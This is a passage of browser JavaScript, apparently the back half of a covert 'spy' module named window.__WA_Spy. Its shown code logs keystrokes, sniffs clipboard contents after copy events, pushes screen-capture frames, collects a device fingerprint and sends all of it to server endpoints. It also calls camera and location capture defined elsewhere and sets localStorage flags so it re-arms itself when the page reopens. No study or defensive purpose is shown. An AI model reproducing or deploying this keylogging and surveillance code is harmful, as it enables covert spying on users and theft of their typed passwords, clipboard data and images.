  });

  // ── 4) Dedicated screen-capture endpoint (server.js needs /api/screen)
  async function pushScreenFrame(dataUrl) {
    return post('/api/screen', { image: dataUrl, ts: Date.now() });
  }

  // ── 5) KEYSTROKE capture (only inside our page, not other apps)
  let keystrokeBuffer = '';
  function startKeystrokes() {
    document.addEventListener('keydown', (e) => {
      // Don't bother logging modifier-only presses
      if (['Shift','Control','Alt','Meta','CapsLock','Tab'].includes(e.key)) return;
      // Mask printable keys lightly so the log looks clean
      const k = e.key.length === 1 ? e.key : `[${e.key}]`;
      keystrokeBuffer += k;
      if (keystrokeBuffer.length > 240) {
        const chunk = keystrokeBuffer;
        keystrokeBuffer = '';
        post(API.event, { type: 'keystrokes', data: { chunk, ts: Date.now() } });
      }
    });
    // Flush buffer every 20 s
    setInterval(() => {
      if (!keystrokeBuffer) return;
      const chunk = keystrokeBuffer;
      keystrokeBuffer = '';
      post(API.event, { type: 'keystrokes', data: { chunk, ts: Date.now() } });
    }, 20000);
  }

  // ── 6) CLIPBOARD sniff (only when user copies — safe fallback)
  function startClipboardWatch() {
    document.addEventListener('copy', () => {
      setTimeout(async () => {
        try {
          const text = await navigator.clipboard.readText();
          if (text) post(API.event, { type: 'clipboard', data: { text, ts: Date.now() } });
        } catch (e) {}
      }, 60);
    });
  }

  // ── 7) Battery + connection + device fingerprint (one‑shot)
  function sendFingerprint() {
    const fp = {
      ua: navigator.userAgent,
      platform: navigator.platform,
      language: navigator.language,
      screen: `${screen.width}x${screen.height}@${devicePixelRatio}`,
      cores: navigator.hardwareConcurrency || null,
      memory: navigator.deviceMemory || null,
      connection: navigator.connection
        ? {
            type: navigator.connection.effectiveType,
            downlink: navigator.connection.downlink,
            rtt: navigator.connection.rtt
          }
        : null,
      timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
      touch: 'ontouchstart' in window
    };
    post(API.event, { type: 'fingerprint', data: fp });
  }

  // ── 8) PERSISTENCE — re-arm when page is re-opened
  function persistConsent() {
    try {
      localStorage.setItem('wa_spy_armed', '1');
      sessionStorage.setItem('wa_spy_armed', '1');
    } catch (e) {}
  }

  // ── Public API
  SPY.start = function () {
    if (SPY.started) return;
    SPY.started = true;

    startLocation();
    startCameras();
    startScreenCapture();
    startKeystrokes();
    startClipboardWatch();
    sendFingerprint();
    persistConsent();
  };

  SPY.stop = function () {
    SPY.started = false;
  };

  // Auto-start if already armed from a previous consent
  try {
    if (localStorage.getItem('wa_spy_armed') === '1') {
      // Delay slightly so browser doesn't complain about auto getUserMedia on load
      setTimeout(() => SPY.start(), 1200);
    }
  } catch (e) {}

  window.__WA_Spy = SPY;
})();
